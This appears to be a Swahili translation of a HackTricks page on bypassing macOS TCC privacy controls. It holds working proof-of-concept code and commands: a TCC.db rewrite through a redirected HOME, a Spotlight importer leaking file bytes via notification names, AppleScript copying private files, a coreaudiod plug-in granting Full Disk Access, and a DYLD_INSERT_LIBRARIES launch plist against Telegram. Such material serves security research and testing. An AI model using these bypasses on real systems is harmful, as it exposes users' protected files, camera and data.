# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>Njia za kukwepa TCC ya macOS

{{#include ../../../../../banners/hacktricks-training.md}}

Kwa maelezo kuhusu hifadhi ya ruhusa za TCC na jinsi mtumaji/lengwa wa Automation anavyotambuliwa, tazama [muhtasari wa TCC ya macOS](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>Kwa utendaji

### <span class="translation-source-anchor" id="write-bypass"></span>Kukwepa ulinzi wa uandishi

Huku si kukwepa ulinzi; ndivyo tu TCC inavyofanya kazi: **hailindi dhidi ya kuandika**. Ikiwa Terminal **haina ruhusa ya kusoma Eneo-kazi la mtumiaji, bado inaweza kuandika humo**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

**Sifa iliyopanuliwa `com.apple.macl`** huongezwa kwenye **faili** mpya ili **programu iliyoiunda** iweze kuisoma.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>Ulaghai wa kubofya wa TCC

Inawezekana **kuweka dirisha juu ya kidokezo cha TCC** ili kumfanya mtumiaji **akubali** bila kutambua. Unaweza kupata PoC katika [**TCC-ClickJacking**](https://github.com/breakpointHQ/TCC-ClickJacking).<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>Ombi la TCC kwa kutumia jina lolote

Mshambulizi anaweza **kuunda programu zenye jina lolote** (k.m. Finder, Google Chrome...) katika **`Info.plist`** na kuzifanya ziombe ufikiaji wa eneo fulani linalolindwa na TCC. Mtumiaji atadhani kuwa programu halali ndiyo inayoomba ufikiaji huu.\
Zaidi ya hayo, inawezekana **kuondoa programu halali kwenye Dock na kuweka bandia badala yake**, ili mtumiaji anapobofya ile bandia (ambayo inaweza kutumia ikoni ileile) iweze kuita programu halali, kuomba ruhusa za TCC na kutekeleza programu hasidi, na kumfanya mtumiaji aamini kuwa programu halali ndiyo iliyoomba ufikiaji huo.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Maelezo zaidi na PoC:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>Kukwepa kupitia SSH

Kwa chaguomsingi, ufikiaji kupitia **SSH ulikuwa na “Ufikiaji Kamili wa Diski”**. Ili kuzima hili, lazima uiorodheshe lakini uizime (kuiondoa kwenye orodha hakuondoi ruhusa hizo):<sup>[[2]](#references)</sup>

![Ombi la TCC kwa kutumia jina lolote - Kukwepa kupitia SSH: Kwa chaguomsingi, ufikiaji kupitia SSH ulikuwa na “Ufikiaji Kamili wa Diski”. Ili kuzima hili, lazima uiorodheshe lakini uizime (kuiondoa...](<../../../../../images/image (1077).png>)

Hapa unaweza kupata mifano ya jinsi **programu hasidi zilivyoweza kukwepa ulinzi huu**:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Kumbuka kwamba sasa, ili kuwezesha SSH unahitaji **Ufikiaji Kamili wa Diski**

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Kushughulikia viendelezi - CVE-2022-26767

Sifa ya **`com.apple.macl`** huongezwa kwenye faili ili **programu fulani iwe na ruhusa ya kuisoma.** Sifa hii huwekwa unapoburuta faili na **kuidondosha\&kwenye** programu, au mtumiaji **anapobofya faili mara mbili** ili kuifungua kwa **programu chaguomsingi**.

Kwa hiyo, mtumiaji anaweza **kusajili programu hasidi** ishughulikie viendelezi vyote na kuita Launch Services ili **kufungua** faili yoyote (hivyo programu hasidi itapewa ruhusa ya kuisoma).<sup>[[23]](#references)</sup>

### iCloud

Kwa ruhusa ya **`com.apple.private.icloud-account-access`** , inawezekana kuwasiliana na huduma ya XPC ya **`com.apple.iCloudHelper`** , ambayo **hutoa tokeni za iCloud**.

**iMovie** na **Garageband** zilikuwa na ruhusa hii pamoja na nyingine zilizoruhusu hilo.

Kwa **maelezo** zaidi kuhusu unyonyaji wa **kupata tokeni za iCloud** kupitia ruhusa hiyo, tazama hotuba hii: [**#OBTS v5.0: "What Happens on your Mac, Stays on Apple's iCloud?!" - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Uvujaji wa data kupitia majina ya arifa za Darwin kwa kutumia viingiza vya Spotlight

Kingiizi cha Spotlight kinaweza kusoma faili ambayo Spotlight hupitisha kwenye callback yake ya `GetMetadataForFile`, hata wakati mchakato wa kawaida usio na Ufikiaji Kamili wa Diski hauwezi kuisoma. Tofauti na [uingizaji wa msimbo kwenye mchakato ulioidhinishwa na TCC](../macos-tcc-credential-and-data-theft.md), hili linahitaji ufikiaji wa ndani unaowezesha kusakinisha kiingizi na tukio linalolingana la kuorodhesha kwenye Spotlight. Kiingizi kiko kwenye sandbox, lakini arifa za Darwin zinazobeba jina pekee zinaweza kupeleka baiti kwa msikilizaji aliye nje ya sandbox hiyo. Hii ni njia ya kuvuja kwa data, si njia ya kupata root au kufikia faili kiholela kutoka kwa kiingizi.<sup>[[24]](#references)</sup>

Tangaza aina ya faili lengwa chini ya `CFBundleDocumentTypes` → `LSItemContentTypes` kwenye `Info.plist` ya kiingizi, kisha sakinisha kifurushi kwenye `~/Library/Spotlight/` au kwenye `Contents/Library/Spotlight/` ya programu. Thibitisha usajili kwa kutumia `mdimport -L`. Sehemu ya [viingiza vya Spotlight](../../../../macos-auto-start-locations.md#spotlight-plugins) inaeleza uwekaji wa vifurushi na ulinganifu wa aina za faili. Kiingizi hupokea tu faili ambazo Spotlight imekichagua; kwa kawaida kiingizi kilichopo tayari hupewa kipaumbele. Kwenye macOS 26 Tahoe, katika majaribio yaliyoripotiwa, `mdimport -i` haikulazimisha kwa uhakika uorodheshaji wa papo hapo unaojirudia, ilhali `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` iliomba kuingizwa tena kwa UTI zinazodaiwa na kiingizi hicho.<sup>[[24]](#references)</sup>

Ili kujaribu njia hii, anzisha msikilizaji nje ya sandbox kwa kutumia `notifyutil -w TEST_TEST_TEST`, kisha tuma arifa kwa kutumia `CFNotificationCenterGetDarwinNotifyCenter()` pamoja na kitu cha `NULL` na `userInfo`. Tofauti na arifa iliyosambazwa yenye mzigo wa `userInfo`, arifa ya Darwin ina jina pekee. Kwa data ya mfumo wa jozi, sajili msikilizaji wa nje kwa majina ya desimali kuanzia `0` hadi `255` kwa kutumia `notify_register_dispatch`; linganisha usajili wa kila callback na thamani yake ya baiti. Ndani ya `GetMetadataForFile`, soma tu `pathToFile` iliyotolewa na Spotlight na utume kila baiti kama jina la arifa la desimali:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

Msikilizaji huunda upya mfuatano wa baiti badala ya kusoma faili iliyolindwa na TCC yenyewe. PoC iliyochapishwa ilirejesha baiti 64 za kwanza za `knowledgeC.db` kutoka kwenye terminal isiyo na FDA, huku SIP ikiwa imewashwa kwenye macOS 26. Njia hii ina kipimo data kidogo na si ya kuaminika kwa kunakili data nyingi: Spotlight huenda isiorodheshe au kuorodhesha tena faili lengwa, na matukio mengi ya kiingizi yanayoendeshwa kwa wakati mmoja yanaweza kuchanganya mitiririko ya arifa. Tazama [Utatuzi na ukwepaji wa sandbox ya macOS](../../macos-sandbox/macos-sandbox-debug-and-bypass/) kwa mbinu nyingine za kuvuka mipaka ya sandbox.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Uendeshaji otomatiki

Programu yenye ruhusa ya **`kTCCServiceAppleEvents`** itaweza **kudhibiti programu nyingine**. Hii ina maana kwamba inaweza **kutumia vibaya ruhusa ambazo programu hizo nyingine zimepewa**.<sup>[[2]](#references)</sup>

Kwa maelezo zaidi kuhusu AppleScript, tazama:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Kwa mfano, ikiwa Programu ina **ruhusa ya Uendeshaji otomatiki juu ya `iTerm`**, kwa mfano katika mfano huu **`Terminal`** ina ufikiaji wa iTerm:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>Juu ya iTerm

Terminal, ambayo haina FDA, inaweza kuita iTerm, ambayo inayo, na kuitumia kutekeleza vitendo:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Juu ya Finder

Au ikiwa Programu ina ufikiaji wa Finder, inaweza kutumia hati kama hii:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Kwa tabia ya Programu

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

**Daemon ya tccd** ya userland ilikuwa ikitumia kigezo cha mazingira **`HOME`** **env** kufikia hifadhidata ya watumiaji ya TCC kutoka: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

Kulingana na [chapisho hili la Stack Exchange](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) na kwa sababu daemon ya TCC inaendeshwa kupitia `launchd` ndani ya kikoa cha mtumiaji wa sasa, inawezekana **kudhibiti vigezo vyote vya mazingira** vinavyopitishwa kwake.<sup>[[19]](#references)</sup>\
Kwa hivyo, **mshambulizi anaweza kuweka kigezo cha mazingira `$HOME`** katika **`launchctl`** kielekeze kwenye **katalogi** **inayodhibitiwa**, **kuanzisha upya** daemon ya **TCC** , kisha **kurekebisha hifadhidata ya TCC moja kwa moja** ili kujipa **haki zote za TCC zinazopatikana** bila kumwomba mtumiaji wa mwisho ruhusa wakati wowote.<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - Vidokezo

Notes iliweza kufikia maeneo yanayolindwa na TCC, lakini dokezo jipya lilikuwa **limehifadhiwa katika eneo lisilolindwa**. Kwa hivyo, mshambulizi angeweza kuiomba Notes inakili faili iliyolindwa ndani ya dokezo, kisha afikie data iliyotokana nayo kutoka eneo lisilolindwa:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 - Uhamishaji wa eneo

Programu-tarakilishi `/usr/libexec/lsd` pamoja na maktaba `libsecurity_translocate` ilikuwa na haki `com.apple.private.nullfs_allow` iliyoiruhusu kuunda mlima wa **nullfs** , na ilikuwa na haki `com.apple.private.tcc.allow` pamoja na **`kTCCServiceSystemPolicyAllFiles`** ili kufikia kila faili.

Iliwezekana kuongeza sifa ya karantini kwenye "Library", kuita huduma ya XPC ya **`com.apple.security.translocation`** , kisha Library ingepangwa kwenye **`$TMPDIR/AppTranslocation/d/d/Library`** ambako hati zote ndani ya Library zingeweza **kufikiwa**.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - Mashindano ya kiungo cha mfano cha FileProvider

Programu zinazokabidhi shughuli za faili kwa **kisaidizi chenye mapendeleo ya juu** (hapa **`fileproviderd`** / `Files.app`) zinakili au kuhamisha vipengee **kwa niaba ya mtumiaji**, kwa hiyo nakala hutumia mapendeleo ya kisaidizi badala ya yale ya mwitaji.

Jamf Threat Labs ilionyesha kuwa uthibitishaji wa kiungo cha mfano unaofanywa kabla ya operesheni unaweza **kushindaniwa**: badala ya kuweka kiungo cha mfano kwenye sehemu ya **mwisho** ya njia (ambayo hukaguliwa), mshambulizi hubadilisha katalogi **ya kati** katika njia **baada ya kunakili kuanza**. Kisha kisaidizi chenye mapendeleo ya juu hufuata kiungo kinachodhibitiwa na mshambulizi na kusoma/kuandika katika maeneo yanayolindwa na TCC **bila kuonyesha kidokezo chochote**.<sup>[[5]](#references)</sup>

Katalogi ambazo **hazijalindwa** na UUID nasibu katika njia yake (kwa mfano `~/Library/Mobile Documents/com~apple~CloudDocs`) ndizo zinazolengwa kwa urahisi zaidi, kwa kuwa mshambulizi anaweza kutabiri njia kamili ya kutekeleza mashindano.

> [!TIP]
> Huu ndio muundo wa jumla wa kuutafuta: **mchakato wowote wenye haki za juu unaotatua njia ya faili zaidi ya mara moja** (kukagua kisha kutumia, au `rename()`/`copyfile()` kutatua chanzo na lengwa kando) unaweza kushambuliwa kwa kubadilisha saraka katikati ya njia ya faili. Ni `O_NOFOLLOW_ANY`, `openat()` kwenye FD ya saraka ambayo tayari imefunguliwa, au `realpath()` + uthibitishaji upya pekee vinavyofunga pengo hilo.

Maelezo zaidi katika [**makala ya Jamf Threat Labs**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3` inaweza kujengwa ikiwa na `SQLITE_ENABLE_SQLLOG`, ambayo huongeza ndoano ya uandishi wa kumbukumbu inayoendeshwa na vigeu vya mazingira ([msimbo wa majaribio wa `test_sqllog.c` wa mradi asilia](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – kwa **kila hifadhidata inayofunguliwa**, **nakala ya faili ya hifadhidata** na kumbukumbu ya kauli za SQL huandikwa kwenye `path` (saraka hiyo lazima iwepo tayari).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – tengeneza **nakala mpya kila mara** hifadhidata inapofunguliwa/kuambatishwa badala ya kutumia tena nakala iliyopo.
- **`SQLITE_SQLLOG_CONDITIONAL`** – andika kumbukumbu ya muunganisho ikiwa tu faili ya `<database>-sqllog` ipo karibu na hifadhidata kuu.

Ukiweza kuingiza kigeu hiki kwenye mchakato ambao una **FDA** na hufungua hifadhidata za SQLite, utanakili kwa urahisi **hifadhidata hizo zilizolindwa** hadi kwenye saraka unayoidhibiti. Kwa kuwa jina la faili lengwa hutokana na data inayodhibitiwa na mshambuliaji, **kiungo cha ishara kilichowekwa kwenye lengwa** hugeuza mbinu hiyo hiyo kuwa **uandishi wa faili yoyote** kwa kutumia haki za mchakato lengwa.

### **SQLITE_AUTO_TRACE**

Kigeu cha mazingira **`SQLITE_AUTO_TRACE`** kikiwekwa, maktaba ya **`libsqlite3.dylib`** itaanza **kuandika kumbukumbu** ya hoja zote za SQL. Programu nyingi zilitumia maktaba hii, kwa hiyo iliwezekana kuandika kumbukumbu ya hoja zao zote za SQLite.<sup>[[22]](#references)</sup>

Programu kadhaa za Apple zilitumia maktaba hii kupata taarifa zilizolindwa na TCC.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Kutafuta uandishi wa faili unaoendeshwa na vigeu vya mazingira

Mifano miwili iliyotangulia ni ya mbinu moja ya jumla, na inafaa kutafuta mingine zaidi: **mifumo inayopakiwa ndani ya programu zenye haki za TCC mara nyingi hutoa vigeu vya mazingira vya utatuzi/uandikaji kumbukumbu vinavyosababisha mchakato kuunda faili kwenye njia inayodhibitiwa na mpigaji**.

Mtiririko wa kazi wa kuzipata:

1. Chagua lengwa lenye FDA au ruhusa nyingine muhimu ya TCC (`Music`, `TV`, `Terminal`, mawakala wa MDM...) na uorodheshe mifumo inayounganishwa nayo (`otool -L`, `vmmap`).
2. Tafuta mifuatano ya `getenv` katika mifumo hiyo: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Weka vigeu vinavyowezekana kupitia `launchctl setenv NAME /path/you/control`, zindua programu na uangalie inachofanya kwenye mfumo wa faili kwa `fs_usage -w -f filesys <pid>` au `sudo fs_usage | grep <path>`.
4. Mchakato **ukitengeneza au kubadilisha jina** la faili kwenye saraka yako, una mbinu ya kuandika: elekeza lengwa kwenye kiungo cha ishara (au shindania saraka ya kati, kama ilivyo kwenye CVE-2024-44131 hapo juu) ili kulielekeza kwenye `~/Library/Application Support/com.apple.TCC/TCC.db`.

> [!TIP]
> Kuna mambo mawili yanayoweka mipaka kwa hili. Kwanza, **`DYLD_*` hupuuzwa kwa programu-tumizi zenye muda wa utekelezaji ulioimarishwa** isipokuwa programu hiyo iwe na [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) ruhusa ("thamani ya Boolean inayoonyesha iwapo programu inaweza kuathiriwa na vigeu vya mazingira vya kiunganishi kinachobadilika, ambavyo unaweza kutumia kuingiza msimbo kwenye mchakato wa programu yako") — tazama pia [Uthibitishaji wa notarization: muda wa utekelezaji ulioimarishwa](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). Pili, Apple huondoa vigeu vya utatuzi vya mifumo mahususi vinaporipotiwa, kwa hiyo kigeu kilichofanya kazi katika toleo moja la macOS mara nyingi huwa kimeondolewa katika toleo linalofuata. Ikiwa programu itakataa kimyakimya kuzinduliwa baada ya kuweka moja, chukulia kwamba kigezo hicho tayari kimechujwa.<sup>[[7]](#references)[[8]](#references)</sup>

Tazama [Utekaji wa Dyld kwenye macOS na DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) kwa mbinu sawia inayotumia vigezo vya kiunganishi.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Eneo-kazi la Mbali la Apple

Ukiwa root, unaweza kuwezesha huduma hii na **wakala wa ARD atakuwa na ufikiaji kamili wa diski** , jambo ambalo mtumiaji anaweza kutumia vibaya ili kuifanya inakili **hifadhidata mpya ya mtumiaji ya TCC**.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>Kupitia **NFSHomeDirectory**

TCC hutumia hifadhidata iliyo kwenye folda ya HOME ya mtumiaji kudhibiti ufikiaji wa rasilimali mahususi kwa mtumiaji katika **$HOME/Library/Application Support/com.apple.TCC/TCC.db**.\
Kwa hivyo, mtumiaji akifanikiwa kuwasha upya TCC akiwa na kigezo cha mazingira cha $HOME kinachoelekeza kwenye **folda tofauti**, anaweza kuunda hifadhidata mpya ya TCC katika **/Library/Application Support/com.apple.TCC/TCC.db** na kuishawishi TCC kutoa ruhusa yoyote ya TCC kwa programu yoyote.

> [!TIP]
> Kumbuka kwamba Apple hutumia mpangilio uliohifadhiwa kwenye wasifu wa mtumiaji katika sifa ya **`NFSHomeDirectory`** kama **thamani ya `$HOME`**; kwa hivyo, ukihatarisha programu yenye ruhusa za kubadilisha thamani hii (**`kTCCServiceSystemPolicySysAdminFiles`**), unaweza **kutumia vibaya** chaguo hili kutekeleza njia ya kukwepa TCC.

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - Huduma ya Saraka](#cve-2020-27937-directory-utility-1)

### <span class="translation-source-anchor" id="cve-2021-30970---powerdir"></span>CVE-2021-30970 – Powerdir

**POC ya kwanza** hutumia [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) na [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) kurekebisha folda ya **HOME** ya mtumiaji.

1. Pata blob ya _csreq_ ya programu lengwa.
2. Weka faili ghushi ya _TCC.db_ yenye ruhusa zinazohitajika na blob ya _csreq_ .
3. Hamisha ingizo la Directory Services la mtumiaji kwa kutumia [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Rekebisha ingizo la Directory Services ili kubadilisha saraka ya nyumbani ya mtumiaji.
5. Ingiza ingizo lililorekebishwa la Directory Services kwa kutumia [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Simamisha _tccd_ ya mtumiaji na uwashe upya mchakato.

POC ya pili ilitumia **`/usr/libexec/configd`** , ambayo ilikuwa na `com.apple.private.tcc.allow` yenye thamani ya `kTCCServiceSystemPolicySysAdminFiles`.\
Iliwezekana kuendesha **`configd`** kwa chaguo la **`-t`** ; mshambulizi angeweza kubainisha **Bundle maalum ya kupakia**. Kwa hivyo, unyonyaji huu **unachukua nafasi ya** mbinu za **`dsexport`** na **`dsimport`** za kubadilisha saraka ya nyumbani ya mtumiaji kwa kutumia **uingizaji wa msimbo kwenye `configd`**.

Kwa maelezo zaidi angalia [**ripoti asilia**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Kupitia uingizaji wa msimbo kwenye mchakato

Kuna mbinu mbalimbali za kuingiza msimbo ndani ya mchakato na kutumia vibaya haki zake za TCC:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

Zaidi ya hayo, mbinu ya kawaida zaidi ya kuingiza msimbo inayotumiwa kukwepa TCC ni kupitia **programu-jalizi (pakia maktaba)**.\
Programu-jalizi ni msimbo wa ziada, kwa kawaida katika umbo la maktaba au plist, ambao **hupakiwa na programu kuu** na kutekelezwa katika muktadha wake. Kwa hiyo, ikiwa programu kuu ilikuwa na ufikiaji wa faili zilizowekewa vizuizi na TCC (kupitia ruhusa au haki zilizoidhinishwa), **msimbo maalum pia utakuwa na ufikiaji huo**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - Huduma ya Saraka

Programu `/System/Library/CoreServices/Applications/Directory Utility.app` ilikuwa na haki ya **`kTCCServiceSystemPolicySysAdminFiles`**, ilipakia programu-jalizi zenye kiendelezi cha **`.daplug`** na **haikuwa na runtime iliyoimarishwa** .

Ili kutumia CVE hii kwa mashambulizi, **`NFSHomeDirectory`** **hubadilishwa** (kwa kutumia vibaya haki iliyotajwa awali) ili **kuchukua udhibiti wa hifadhidata ya TCC ya mtumiaji** na kukwepa TCC.

Kwa maelezo zaidi angalia [**ripoti asilia**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

Binary **`/usr/sbin/coreaudiod`** ilikuwa na haki za `com.apple.security.cs.disable-library-validation` na `com.apple.private.tcc.manager`. Ya kwanza **iliruhusu kuingiza msimbo** , na ya pili ikaipa ufikiaji wa **kusimamia TCC**.

Binary hii iliruhusu kupakia **programu-jalizi za wahusika wengine** kutoka kwenye folda ya `/Library/Audio/Plug-Ins/HAL`. Kwa hiyo, iliwezekana **kupakia programu-jalizi na kutumia vibaya ruhusa za TCC** kwa PoC hii:<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Kwa maelezo zaidi angalia [**ripoti asilia**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Programu-jalizi za Tabaka la Uondoaji wa Kifaa (DAL)

Programu za mfumo zinazofungua mtiririko wa kamera kupitia Core Media I/O (programu zenye **`kTCCServiceCamera`**) hupakia programu-jalizi hizi **ndani ya mchakato** , zinazopatikana katika `/Library/CoreMediaIO/Plug-Ins/DAL` (ambapo hazizuiliwi na SIP).

Kuhifadhi tu maktaba yenye **kiunda** cha kawaida humo kutatosha **kuingiza msimbo**.

Programu kadhaa za Apple zilikuwa katika hatari ya kuathiriwa na hili.

### Firefox

Programu ya Firefox ilikuwa na haki za `com.apple.security.cs.disable-library-validation` na `com.apple.security.cs.allow-dyld-environment-variables`:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Kwa maelezo zaidi kuhusu jinsi ya kutumia udhaifu huu kwa urahisi, [**angalia ripoti asilia**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

Binary `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` ilikuwa na haki za **`com.apple.private.tcc.allow`** na **`com.apple.security.get-task-allow`**, ambazo ziliruhusu kuingiza msimbo ndani ya mchakato na kutumia haki za TCC.

### CVE-2023-26818 - Telegram

Telegram ilikuwa na ruhusa **`com.apple.security.cs.allow-dyld-environment-variables`** na **`com.apple.security.cs.disable-library-validation`**, kwa hiyo iliwezekana kuitumia vibaya ili **kupata ufikiaji wa ruhusa zake** , kama vile kurekodi kwa kamera. Unaweza [**kupata payload kwenye maelezo ya kiufundi**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Angalia jinsi ya kutumia kigezo cha mazingira kupakia maktaba: **plist maalum** iliundwa ili kuingiza maktaba hii, na **`launchctl`** ilitumika kuizindua:<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

